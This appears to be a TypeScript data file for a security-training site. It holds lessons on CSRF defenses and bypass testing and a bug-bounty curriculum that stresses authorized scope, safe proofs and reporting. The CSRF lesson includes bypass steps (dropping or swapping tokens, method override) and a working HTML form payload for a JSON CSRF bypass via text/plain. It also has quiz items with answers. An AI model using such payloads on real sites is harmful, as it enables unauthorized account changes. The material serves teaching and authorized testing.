            { t: 'img', id: 'csrf:defense-matrix', caption: 'CSRF defense layers and the exact failure modes hunters check during assessments.' },
            { t: 'visual', id: 'samesite-matrix', caption: 'How SameSite=Strict, SameSite=Lax, and SameSite=None treat cross-site GET vs POST.' },
            { t: 'img', id: 'web:cookies-sop-cors', caption: 'Reference: Origin rules, Cookie flags, and why CORS misconfigs differ from CSRF.' },
            { t: 'note', kind: 'tip', v: 'Never rely solely on SameSite=Lax if your app modifies state inside GET endpoints (like /logout, /approve?id=1, or OAuth links) — top-level GET navigations still carry Lax cookies.' },
          ],
        },
        {
          id: 'csrf-bypasses', title: 'Testing & bypassing weak CSRF checks safely', mins: 14, icon: 'bug',
          blocks: [
            { t: 'p', v: 'Many modern apps attempt CSRF protection but leave subtle validation gaps. During authorized testing, probe these systematically on high-impact actions (email change, password reset, API key generation, role grants).' },
            { t: 'steps', v: [
              { title: 'Remove or blank the token', v: 'Drop the csrf_token parameter completely or send csrf_token="" — some backends only validate if the field is present.' },
              { title: 'Swap tokens between accounts', v: 'Use Account B’s valid CSRF token in Account A’s request to test whether tokens are bound to the user session.' },
              { title: 'Switch POST to GET (Method override)', v: 'Try converting POST body parameters to query parameters, or test ?_method=POST.' },
              { title: 'Probe JSON endpoints with text/plain', v: 'If the backend ignores Content-Type: application/json and parses raw body bytes, an HTML form with enctype="text/plain" skips CORS preflight.' },
            ] },
            { t: 'code', lang: 'html', v: '<!-- JSON CSRF bypass when server fails to enforce Content-Type: application/json -->\n<form action="https://api.target.tld/v1/profile" method="POST" enctype="text/plain">\n  <input name=\'{"email":"test+csrf@example.test","x":"\' value=\'"}\' />\n</form>' },
            { t: 'note', kind: 'warn', v: 'Always use your own test accounts (Account A & Account B) inside an authorized scope, and demonstrate the state change cleanly without targeting real users.' },
            { t: 'quiz', q: 'An API expects JSON and has no CSRF token, yet rejects application/json cross-origin forms via CORS preflight. What check should a hunter test?', options: ['Whether the server accepts text/plain or form-urlencoded without validating Content-Type', 'Whether HTML5 disables SameSite', 'Whether DNSSEC is enabled'], answer: 0, why: 'If the server parses JSON regardless of Content-Type, a simple text/plain HTML form avoids CORS preflight completely.' },
          ],
        },
      ],
    },
  ],
}

/* ================================================================
   COURSE 4 — BUG BOUNTY HUNTER PATH 2026
   Original, authorized-testing curriculum. The locally supplied Command
   Injections lesson informed the defensive framing for module 10.
================================================================ */
const hunterPath2026: Course = {
  id: 'bug-bounty-hunter-2026',
  title: 'Bug Bounty Hunter Path 2026',
  tagline: 'A 39-lesson field path for moving from clean reconnaissance to clear, evidence-led reports — always within written authorization.',
  level: 'Zero → Hero',
  color: '#37d6ff',
  icon: 'target',
  cover: cover('1518770660439-4636190af475'),
  hero: 'https://images.unsplash.com/photo-1558494949-ef010cbdcc31?w=1400&h=600&fit=crop&auto=format',
  outcomes: [
    'Choose a program, scope, and test plan that keep your work authorized',
    'Build a repeatable asset-to-evidence reconnaissance workflow',
    'Test common web and API weakness classes with safe proof techniques',
    'Write reports that let a triager reproduce impact quickly',
  ],
  chapters: [
    {
      title: '01 · Mission control',
      lessons: [
        { id: 'path-charter', title: '01. Your hunter charter', mins: 8, icon: 'shield', blocks: [
          { t: 'p', v: 'A productive hunt begins before the proxy opens. Your charter is a short note containing the program URL, in-scope assets, prohibited actions, testing window, and a stop condition.' },
          { t: 'visual', id: 'hunter-loop', caption: 'A disciplined hunt loops from authorization to evidence, not from tool to tool.' },
          { t: 'note', kind: 'warn', v: 'Only test assets that are explicitly in scope. If an asset, action, or data set is unclear, stop and ask the program rather than guessing.' },
        ] },
        { id: 'path-program-selection', title: '02. Pick a program you can finish', mins: 9, icon: 'target', blocks: [
          { t: 'p', v: 'For a first serious program, choose a readable policy, a reachable web application, and enough legal test accounts to compare roles. Wide scope is useful only when you can keep notes.' },
          { t: 'table', head: ['Signal', 'Why it matters'], rows: [['Clear scope', 'Lets you prove where you are allowed to test'], ['Safe harbor', 'Explains good-faith research protections'], ['Test accounts', 'Makes authorization testing realistic'], ['Response history', 'Shows the program is actively triaging']] },
          { t: 'quiz', q: 'What is the best reason to skip an interesting endpoint?', options: ['It looks difficult', 'It is not explicitly authorized', 'It returns JSON'], answer: 1, why: 'Scope is the boundary that makes research authorized. Curiosity does not replace written permission.' },
        ] },
        { id: 'path-lab', title: '03. Build a safe practice lab', mins: 10, icon: 'server', blocks: [
          { t: 'p', v: 'Use intentionally vulnerable labs and your own local applications to learn mechanics. Separate practice credentials, a dedicated browser profile, and a notes folder from real program work.' },
          { t: 'steps', v: [{ title: 'Browser profile', v: 'Create a clean profile for the program and label each account role.' }, { title: 'Proxy project', v: 'Save a project per target; never mix cookies across programs.' }, { title: 'Evidence folder', v: 'Store redacted requests, timestamps, and screenshots by finding.' }] },
          { t: 'note', kind: 'tip', v: 'A tidy lab pays back later: the same request that proves a lab lesson becomes the template for a clean report.' },
        ] },
        { id: 'path-note-taking', title: '04. Notes that survive the hunt', mins: 7, icon: 'book', blocks: [
          { t: 'p', v: 'Record facts, not hunches: asset, endpoint, role, input, expected behavior, observed behavior, and the next smallest test. This prevents duplicated effort and makes reporting almost automatic.' },
          { t: 'code', lang: 'text', v: 'asset: app.example.test\nendpoint: GET /api/projects/{id}\nroles: account-A, account-B\nexpected: account-B receives 403 for A-owned object\nobserved: pending verification\nnext: create harmless test object under account-A' },
        ] },
      ],
    },
    {
      title: '02 · Asset intelligence',
      lessons: [
        { id: 'path-passive-recon', title: '05. Passive recon first', mins: 11, icon: 'eye', blocks: [
          { t: 'p', v: 'Start with sources that do not interact with the target: program scope, public documentation, certificate transparency, public repositories, and archived URLs. Build an asset inventory before sending requests.' },
          { t: 'visual', id: 'recon-funnel', caption: 'Reduce a broad, authorized asset list into a focused set of reachable, documented surfaces.' },
          { t: 'list', v: ['Normalize names: app, API, admin, mobile, staging.', 'Tag each asset by source and scope status.', 'Keep discoveries separate from claims of a vulnerability.'] },
        ] },
        { id: 'path-active-mapping', title: '06. Gentle surface mapping', mins: 10, icon: 'network', blocks: [
          { t: 'p', v: 'Once you have scope, browse normally and map the features a legitimate user can reach. Favor low-rate, documented interaction and preserve normal application availability.' },
          { t: 'cards', v: [{ icon: 'globe', title: 'Web flows', v: 'Registration, profile, search, uploads, billing, support.' }, { icon: 'code', title: 'API flows', v: 'Documented routes, versions, object IDs, and error shapes.' }, { icon: 'lock', title: 'Trust boundaries', v: 'Role changes, invitations, exports, and approval steps.' }] },
        ] },
        { id: 'path-content-discovery', title: '07. Content discovery without noise', mins: 9, icon: 'layers', blocks: [
          { t: 'p', v: 'Directories and old routes are useful clues, but rate limits and program rules are part of the system. Begin with small, relevant wordlists and review responses manually before scaling.' },
          { t: 'note', kind: 'warn', v: 'Do not use high-volume discovery, credential attacks, or disruptive scans unless the policy explicitly permits them. Respect rate limits and halt on instability.' },
          { t: 'quiz', q: 'Which result deserves manual review first?', options: ['A unique 200 response tied to a documented feature', 'Thousands of identical 404s', 'A rate-limit warning'], answer: 0, why: 'A distinct, in-scope response is evidence of an application surface; volume alone is not value.' },
        ] },
        { id: 'path-attack-surface', title: '08. Make an attack-surface map', mins: 8, icon: 'map', blocks: [
          { t: 'p', v: 'Turn browsing into a map: actors on one side, data objects in the center, and actions on the other. The gaps between roles, objects, and actions are where high-quality hypotheses live.' },
          { t: 'table', head: ['Object', 'Actors', 'High-value action'], rows: [['Invoice', 'Owner, finance admin', 'Read / export / refund'], ['Project', 'Member, owner', 'Invite / change role / delete'], ['API token', 'User, administrator', 'Create / rotate / revoke']] },
        ] },
      ],
    },
    {
      title: '03 · Web weakness craft',
      lessons: [
        { id: 'path-inputs', title: '09. Input handling & injection mindset', mins: 12, icon: 'code', blocks: [
          { t: 'p', v: 'Injection is a design failure: application data is accidentally interpreted as part of a query, template, or command. Start by identifying the interpreter and then use harmless, context-appropriate probes in your own lab.' },
          { t: 'cards', v: [{ icon: 'server', title: 'Database', v: 'Parameterized queries keep data separate from query syntax.' }, { icon: 'terminal', title: 'Operating system', v: 'Avoid shell construction; use argument arrays and allowlists.' }, { icon: 'code', title: 'Browser', v: 'Encode for the correct HTML, attribute, URL, or script context.' }] },
          { t: 'note', kind: 'info', v: 'The goal of an early test is to establish a safe signal, not to retrieve data or execute a destructive action.' },
        ] },
        { id: 'path-command-injection', title: '10. Command injection: recognize & prevent', mins: 13, icon: 'terminal', blocks: [
          { t: 'p', v: 'Command injection can occur when application-controlled data is assembled into an operating-system command. The supplied study material illustrates this risk across server-side languages; the reliable fix is to avoid shell interpretation altogether.' },
          { t: 'visual', id: 'command-safety', caption: 'Data should reach a program as an argument, not be concatenated into a shell command.' },
          { t: 'table', head: ['Safer design', 'Why'], rows: [['Argument-array process API', 'Keeps data distinct from shell syntax'], ['Strict allowlist', 'Limits accepted filenames or options'], ['Least-privilege service user', 'Reduces impact if a flaw exists'], ['Structured logging', 'Makes unexpected input visible']] },
          { t: 'note', kind: 'warn', v: 'Do not run command-execution payloads against live targets unless the program explicitly permits the method and you have a non-destructive proof plan.' },
        ] },
        { id: 'path-xss', title: '11. Browser trust boundaries', mins: 12, icon: 'fire', blocks: [
          { t: 'p', v: 'Cross-site scripting is a failure to keep untrusted content from becoming browser code. Classify where data enters, where it is stored, and the exact context in which it is rendered.' },
          { t: 'visual', id: 'xss-flow', caption: 'The key question is whether untrusted input crosses into an executable browser context.' },
          { t: 'list', v: ['Trace the value from input to response or DOM sink.', 'Use a harmless proof only in an authorized environment.', 'Explain affected users, required interaction, and mitigations such as context-aware encoding and CSP.'] },
        ] },
        { id: 'path-authz', title: '12. Authorization as a matrix', mins: 13, icon: 'key', blocks: [
          { t: 'p', v: 'Broken access control is best tested as a matrix, not a guessing game. Create authorized test accounts with different roles, then compare the same harmless object action across them.' },
          { t: 'visual', id: 'idor-flow', caption: 'A strong proof compares two authorized accounts and demonstrates a missing server-side ownership check.' },
          { t: 'steps', v: [{ title: 'Create two test identities', v: 'Use accounts you control and a harmless object you created.' }, { title: 'Capture a normal request', v: 'Document the owner role and expected response.' }, { title: 'Repeat as another role', v: 'Check only the specific authorized object/action hypothesis.' }] },
        ] },
      ],
    },
    {
      title: '04 · APIs, identity & logic',
      lessons: [
        { id: 'path-api', title: '13. API contracts & object boundaries', mins: 11, icon: 'globe', blocks: [
          { t: 'p', v: 'Modern applications expose the same business rules through APIs. Compare documented fields, client behavior, and server responses to find places where the server trusts a client-supplied object or role.' },
          { t: 'table', head: ['Question', 'Safe evidence'], rows: [['Who owns this object?', 'Two test accounts and a created test object'], ['What fields are server-controlled?', 'Documented response versus submitted fields'], ['What changes state?', 'A reversible action in a test account']] },
        ] },
        { id: 'path-session', title: '14. Session & account lifecycle', mins: 10, icon: 'lock', blocks: [
          { t: 'p', v: 'Look at the complete lifecycle: signup, verification, password reset, login, role change, logout, and account deletion. Bugs often appear in the handoff between two otherwise sound steps.' },
          { t: 'note', kind: 'tip', v: 'Write the intended state machine before you test it. It turns vague ideas such as “maybe MFA can be skipped” into a precise, authorized hypothesis.' },
          { t: 'quiz', q: 'What should a password-reset finding demonstrate?', options: ['A strange-looking token', 'A reproducible path to an unauthorized account outcome', 'A long URL'], answer: 1, why: 'Impact comes from a demonstrable unauthorized outcome, not from an unusual implementation detail alone.' },
        ] },
        { id: 'path-business-logic', title: '15. Business logic: test assumptions', mins: 12, icon: 'zap', blocks: [
          { t: 'p', v: 'Logic flaws appear when a valid feature is used in an order, quantity, or combination its designer did not expect. Model the normal flow, then test a single changed assumption using your own test data.' },
          { t: 'cards', v: [{ icon: 'award', title: 'Promotions', v: 'Can a benefit be applied outside its intended condition?' }, { icon: 'layers', title: 'Workflows', v: 'Can a confirmation or approval step be bypassed?' }, { icon: 'network', title: 'Concurrency', v: 'Does a state change remain correct when requests arrive close together?'}] },
        ] },
        { id: 'path-ssrf', title: '16. Server-side fetch features', mins: 11, icon: 'server', blocks: [
          { t: 'p', v: 'Importers, previews, webhooks, and document renderers create a boundary where the server fetches something on behalf of a user. Treat these features carefully: availability and internal services are at risk.' },
          { t: 'visual', id: 'ssrf-flow', caption: 'A fetch feature can accidentally turn an external request into an internal-network request.' },
          { t: 'note', kind: 'warn', v: 'Use the program’s approved out-of-band collaborator or a target you control to validate blind behavior. Never query cloud metadata or internal addresses without explicit authorization.' },
        ] },
      ],
    },
    {
      title: '05 · Evidence to impact',
      lessons: [
        { id: 'path-validation', title: '17. Validate without overreaching', mins: 9, icon: 'check', blocks: [
          { t: 'p', v: 'A finding is ready when the smallest possible proof demonstrates the security property that failed. Stop once the proof is clear; collecting more data rarely improves a report and may create harm.' },
          { t: 'list', v: ['Use accounts, files, and callbacks you control.', 'Redact secrets, tokens, and personal data from evidence.', 'Record exact timestamps, roles, and expected versus observed behavior.'] },
        ] },
        { id: 'path-severity', title: '18. Explain impact & severity', mins: 10, icon: 'award', blocks: [
          { t: 'p', v: 'Severity is a reasoned story about realistic impact, not a score you demand. Explain the affected asset, preconditions, attacker capability, affected users, and the concrete security outcome.' },
          { t: 'visual', id: 'severity-scale', caption: 'Use severity as a communication aid; the evidence and business consequence carry the report.' },
          { t: 'note', kind: 'tip', v: 'Separate demonstrated impact from plausible impact. Triagers appreciate a clear boundary between what you proved and what they should investigate.' },
        ] },
        { id: 'path-report', title: '19. The evidence-led report', mins: 14, icon: 'book', blocks: [
          { t: 'p', v: 'A report should be reproducible by someone who has never seen your target. Lead with the outcome, then give a narrow, numbered path from a clean account to proof.' },
          { t: 'steps', v: [{ title: 'Title & summary', v: 'State weakness, location, and outcome in plain language.' }, { title: 'Prerequisites', v: 'Name the test account role and any safe setup required.' }, { title: 'Steps & evidence', v: 'Use numbered actions, sanitized requests, and annotated screenshots.' }, { title: 'Impact & fix direction', v: 'Explain who is affected and the server-side control that should be enforced.' }] },
          { t: 'quiz', q: 'What makes a report easy to triage?', options: ['More screenshots than text', 'A narrow reproduction with clear expected and observed results', 'A high severity label in the title'], answer: 1, why: 'A triager needs to reproduce the issue, understand impact, and route it quickly.' },
        ] },
        { id: 'path-routine', title: '20. Your 2026 hunting routine', mins: 8, icon: 'flag', blocks: [
          { t: 'p', v: 'Consistency compounds. Rotate through one program at a time: review scope, refresh your map, choose one hypothesis, collect minimal evidence, and write up learning notes even when it is not a finding.' },
          { t: 'visual', id: 'hunter-loop', caption: 'Finish every cycle with a decision: report, monitor, document, or stop.' },
          { t: 'note', kind: 'tip', v: 'The path does not end with a badge. Re-read disclosed reports, improve one workflow each month, and keep your work respectful of the people running the systems you test.' },
        ] },
      ],
    },
  ],
}

hunterPath2026.chapters.push(chapterA, chapterB, chapterC)
for (const ch of [chapterA, chapterB, chapterC]) {
  for (const l of ch.lessons) {
    const extra = DEEP[l.id]
    if (!extra) continue
    const q = l.blocks.map(b => b.t).lastIndexOf('quiz')
    l.blocks.splice(q === -1 ? l.blocks.length : q, 0, ...extra)
  }
}

/* Append expanded study sections; reading time grows with the added material. */
const BOOSTS: [Course, Record<string, LBlock[]>][] = [[cyberIntro, BOOST_A], [burp, BOOST_A], [bugbounty, BOOST_B], [hunterPath2026, BOOST_C]]
for (const [c, extra] of BOOSTS) for (const ch of c.chapters) for (const l of ch.lessons) {
  const add = extra[l.id]
  if (!add) continue
  l.blocks.push(...add)
  l.mins += Math.max(4, Math.round(add.length * 1.2))
}

export const COURSES: Course[] = [cyberIntro, linuxCourse, netCourse, burp, bugbounty, hunterPath2026]
export const courseById = (id: string) => COURSES.find(c => c.id === id)
